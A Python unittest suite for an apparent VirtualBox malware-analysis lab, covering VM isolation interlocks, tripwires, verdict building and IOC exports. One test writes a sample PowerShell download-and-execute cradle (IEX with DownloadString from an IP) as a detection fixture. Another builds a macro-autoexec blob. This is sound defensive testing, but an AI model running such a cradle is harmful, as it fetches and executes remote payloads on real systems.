import argparse
import contextlib
import io
import json
import sys
import tempfile
import unittest
import unittest.mock
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import lab as lab_module
import verdict
from lab import Lab, LabConfig, LabError, VBox


class FakeVBox(VBox):
    def __init__(self, info=None):
        super().__init__("VBoxManage", dry_run=False)
        self.calls = []
        self.info = info or {}

    def run(self, *args, check=True):
        self.calls.append(args)
        if args[:2] == ("list", "vms"):
            return ('"UbuntuBase" {11111111-1111-1111-1111-111111111111}\n'
                    '"SL-test" {22222222-2222-2222-2222-222222222222}\n'
                    '')
        if args and args[0] == "showvminfo":
            lines = [f'{k}="{v}"' for k, v in self.info.items()]
            return "\n".join(lines) + "\n"
        if len(args) > 3 and args[0] == "controlvm" and args[2] == "screenshotpng":
            Path(args[3]).parent.mkdir(parents=True, exist_ok=True)
            Path(args[3]).write_bytes(b"\x89PNG fake")
        return ""


class DetectionTripwireTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)
        patcher = unittest.mock.patch.object(lab_module, "ROOT", self.root)
        patcher.start()
        self.addCleanup(patcher.stop)
        self.addCleanup(self.tmp.cleanup)

    def make_lab(self, info=None, config=None):
        config = config or LabConfig()
        vbox = FakeVBox(info)
        return Lab(config, vbox), config, vbox

    # --- interlocks ---
    def test_lab_commands_refuse_pc_vm(self):
        lab, _, _ = self.make_lab()
        for fn in (lambda: lab.require_lab_vm("PC-daily"),
                   lambda: lab.tripwire("PC-daily", 2, "x"),
                   lambda: lab.destroy("PC-daily", True),
                   lambda: lab.panic.__self__.require_lab_vm("PC-daily")):
            with self.assertRaises(LabError):
                fn()

    def test_pc_commands_refuse_lab_vm(self):
        lab, _, _ = self.make_lab()
        with self.assertRaises(LabError):
            lab.require_pc_vm("SL-test")
        with self.assertRaises(LabError):
            lab.pc_start("SL-test")

    def test_config_prefix_overlap_rejected(self):
        cfg = self.root / "config.json"
        cfg.write_text(json.dumps({"vm_prefix": "SL-", "pc_vm_prefix": "SL-PC-"}))
        with self.assertRaises(LabError):
            LabConfig.load(cfg, explicit=True)

    def test_config_tripwire_validation(self):
        cfg = self.root / "config.json"
        cfg.write_text(json.dumps({"tripwire": {"max_domains": -1}}))
        with self.assertRaises(LabError):
            LabConfig.load(cfg, explicit=True)
        cfg.write_text(json.dumps({"tripwire": {"max_domains": 10}}))
        self.assertEqual(LabConfig.load(cfg, explicit=True).tripwire,
                         {"max_domains": 10})

    # --- tripwire execution ---
    def test_tripwire_l2_disconnects_and_pauses(self):
        lab, _, vbox = self.make_lab(
            {"VMState": "running", "nic1": "nat", "nic2": "none"})
        with contextlib.redirect_stdout(io.StringIO()):
            result = lab.tripwire("SL-test", 2, "test")
        self.assertIn(("controlvm", "SL-test", "setlinkstate1", "off"),
                      vbox.calls)
        self.assertIn(("controlvm", "SL-test", "pause"), vbox.calls)
        self.assertEqual(result["level"], 2)

    def test_tripwire_l3_requires_manifest(self):
        lab, _, vbox = self.make_lab({"VMState": "running"})
        with self.assertRaises(LabError):
            lab.tripwire("SL-test", 3, "test")
        self.assertNotIn(("unregistervm", "SL-test", "--delete"), vbox.calls)

    def test_tripwire_l3_destroys_and_deletes_iso_keeps_evidence(self):
        lab, _, vbox = self.make_lab({"VMState": "running", "nic1": "intnet"})
        runs = self.root / "runs"
        runs.mkdir()
        (runs / "SL-test.json").write_text(json.dumps({"name": "SL-test"}))
        staging = self.root / "staging"
        staging.mkdir()
        iso = staging / "sample.iso"
        iso.write_bytes(b"iso")
        iso.chmod(0o444)
        bundle = self.root / "bundle"
        bundle.mkdir()
        (bundle / "report.json").write_text("{}")
        with contextlib.redirect_stdout(io.StringIO()):
            result = lab.tripwire("SL-test", 3, "egress", iso_path=iso,
                                  evidence_dir=bundle)
        self.assertIn(("controlvm", "SL-test", "poweroff"), vbox.calls)
        self.assertIn(("unregistervm", "SL-test", "--delete"), vbox.calls)
        self.assertFalse(iso.exists())
        self.assertTrue((bundle / "report.json").exists())
        self.assertTrue((bundle / "tripwire.png").exists())
        self.assertEqual(result["level"], 3)

    def test_tripwire_dry_run_touches_nothing(self):
        config = LabConfig()
        vbox = VBox("VBoxManage", dry_run=True)
        lab = Lab(config, vbox)
        with contextlib.redirect_stdout(io.StringIO()):
            result = lab.tripwire("SL-test", 3, "test")
        self.assertTrue(result["dry_run"])

    # --- PC mode defaults ---
    def pc_args(self, **over):
        base = dict(name="daily", os=None, base_vm=None, snapshot=None,
                    cpus=None, memory_mb=None, network="nat",
                    bridge_adapter=None, clipboard=False, drag_drop=False,
                    shared_folder=None, shared_readonly=False, usb=False,
                    no_audio=False, accel_3d=False, no_auto_snapshot=False)
        base.update(over)
        return argparse.Namespace(**base)

    def test_pc_create_defaults_nat_clipboard_off_no_shared(self):
        lab, _, vbox = self.make_lab()
        with contextlib.redirect_stdout(io.StringIO()):
            name = lab.pc_create(self.pc_args())
        self.assertEqual(name, "PC-daily")
        flat = [" ".join(c) for c in vbox.calls]
        self.assertTrue(any("--nic1 nat" in c for c in flat))
        self.assertTrue(any("--clipboard-mode disabled" in c for c in flat))
        self.assertTrue(any("--drag-and-drop disabled" in c for c in flat))
        self.assertFalse(any(c[0] == "sharedfolder" for c in vbox.calls))
        self.assertFalse(any("Link" in c for c in vbox.calls))  # full clone
        self.assertTrue(any("pc-clean-start" in c for c in flat))

    def test_pc_panic_stop_never_destroys(self):
        lab, _, vbox = self.make_lab()
        with contextlib.redirect_stdout(io.StringIO()):
            lab.pc_panic_stop("PC-daily")
        self.assertIn(("controlvm", "PC-daily", "poweroff"), vbox.calls)
        self.assertFalse(any(c[0] == "unregistervm" for c in vbox.calls))

    # --- layers ---
    def test_layers_report_nat_mismatch_fails(self):
        lab, _, _ = self.make_lab(
            {"VMState": "poweroff", "nic1": "nat",
             "clipboard-mode": "disabled", "drag-and-drop": "disabled",
             "vrde": "off"})
        report = lab.layers_report("SL-test",
                                   expected_profile="isolated-intnet")
        self.assertGreaterEqual(report["fails"], 1)
        self.assertFalse(report["ok"])

    # --- verdict layers/attack/family ---
    def test_verdict_attack_and_family(self):
        report = verdict.build_verdict(
            triage={"detection": {
                "findings": [{"rule_id": "x", "layer": "static_rules",
                              "severity": "high", "score": 40,
                              "title": "Process injection API combo",
                              "detail": "VirtualAllocEx", "evidence": ""}],
                "layer_scores": {"static_rules": 40},
                "evasion_techniques": ["VirtualBox artifact check"],
                "indicators": {"urls": [], "ips": [], "domains": []}}},
            scanners={"malwarebazaar": {"found": True,
                                        "signature": "TestFamily",
                                        "tags": ["loader"]}})
        self.assertEqual(report["verdict"], "malicious")
        self.assertTrue(any("TestFamily" in t for t in report["family_tags"]))
        self.assertTrue(any(t["id"] == "T1055"
                            for t in report["attack_techniques"]))
        md = verdict.render_markdown(report)
        self.assertIn("MITRE ATT&CK", md)
        self.assertIn("Detection layers", md)

    # --- commands ---
    def test_history_and_guide_and_tools(self):
        bundle = self.root / "reports" / "check-abc"
        bundle.mkdir(parents=True)
        (bundle / "report.json").write_text(json.dumps(
            {"verdict": "suspicious", "score": 40,
             "file": {"name": "x.exe"},
             "generated_at_utc": "2026-12-19T00:00:00Z"}))
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            self.assertEqual(lab_module.cmd_history("suspicious", 10), 0)
            self.assertEqual(lab_module.cmd_guide(), 0)
            self.assertEqual(lab_module.cmd_tools(LabConfig()), 0)
        self.assertIn("x.exe", out.getvalue())

    def test_check_batch_and_ioc_exports(self):
        sample = self.root / "evil.ps1"
        sample.write_text(
            "powershell -enc aQBmAA==; IEX (New-Object Net.WebClient)."
            "DownloadString('http://185.220.101.4/payload.exe')\n")
        config = LabConfig()
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            code = lab_module.cmd_check(
                config, sample, self.root / "bundle",
                use_clamav=False, use_vt=False, use_mb=False,
                use_cache=False)
        bundle = self.root / "bundle"
        for name in ("report.json", "blocklist.txt", "suricata.rules",
                     "stix.json", "sigma.yml", "yara.yar"):
            self.assertTrue((bundle / name).is_file(), name)
        report = json.loads((bundle / "report.json").read_text())
        self.assertIn(report["verdict"], ("suspicious", "malicious"))
        self.assertIn("185[.]220[.]101[.]4",
                      (bundle / "report.md").read_text()
                      + json.dumps(report))

    def test_tune_lab_never_enables_channels(self):
        lab, _, vbox = self.make_lab({"VMState": "poweroff"})
        with contextlib.redirect_stdout(io.StringIO()):
            lab_module.cmd_tune(lab, "SL-test", "stealth-lab")
        flat = " ".join(" ".join(c) for c in vbox.calls)
        self.assertIn("--paravirtprovider none", flat)
        self.assertNotIn("sharedfolder", flat)
        self.assertIn("--clipboard-mode disabled", flat)
        self.assertIn("--accelerate-3d off", flat)
        self.assertIn("--audio-in off", flat)
        self.assertNotIn("bidirectional", flat)
        self.assertNotIn("bridged", flat)

    def test_trust_labels(self):
        config = lab_module.LabConfig()
        self.assertEqual(lab_module.trust_label("SL-x", config)[0], "red")
        self.assertEqual(lab_module.trust_label("PC-daily", config)[0],
                         "green")
        self.assertEqual(
            lab_module.trust_label(config.base_vm, config)[0], "yellow")
        self.assertEqual(
            lab_module.trust_label("Win11Template", config)[0], "yellow")

    def test_template_hash_recorded_and_change_warns(self):
        lab, config, vbox = self.make_lab(
            {"VMState": "poweroff", "nic1": "none"})
        with unittest.mock.patch.object(lab_module, "ROOT", self.root):
            lab._check_template("Win11Base", "clean")
            record = self.root / "runs" / ".template-Win11Base.json"
            self.assertTrue(record.is_file())
            vbox.info["memory"] = "8192"
            err = io.StringIO()
            with contextlib.redirect_stderr(err):
                lab._check_template("Win11Base", "clean")
            self.assertIn("changed since", err.getvalue())

    def test_template_running_with_network_warns(self):
        lab, config, vbox = self.make_lab(
            {"VMState": "running", "nic1": "nat"})
        err = io.StringIO()
        with unittest.mock.patch.object(lab_module, "ROOT", self.root), \
                contextlib.redirect_stderr(err):
            lab._check_template("Win11Base", "clean")
        self.assertIn("RUNNING with", err.getvalue())

    def test_macro_raptor_heuristic(self):
        import detection
        blob = b"\xd0\xcf\x11\xe0" + b" AutoOpen Shell( powershell " * 4
        result = detection.analyze_sample(blob, "invoice.doc")
        ids = [f["rule_id"] for f in result["findings"]]
        self.assertIn("macro_autoexec_plus_action", ids)

    def test_tools_lists_olevba_and_yara_x(self):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            lab_module.cmd_tools(lab_module.LabConfig())
        text = out.getvalue()
        self.assertIn("olevba", text)
        self.assertIn("YARA-X", text)

    def test_parser_new_commands(self):
        parser = lab_module.build_parser()
        for argv in (["layers", "SL-x"], ["tripwire", "SL-x", "--level", "3",
                                         "--yes"],
                     ["tools"], ["guide"], ["history"],
                     ["pc", "create", "--name", "daily"],
                     ["pc", "status", "PC-daily"],
                     ["sinkhole", "--duration", "1"], ["panel"],
                     ["tune", "SL-x", "--profile", "pc"],
                     ["memscan", "dump.elf"],
                     ["check", "a.exe", "b.exe"],
                     ["watch", "SL-x", "--tripwire-on", "egress"]):
            args = parser.parse_args(argv)
            self.assertTrue(args.command)


if __name__ == "__main__":
    unittest.main()
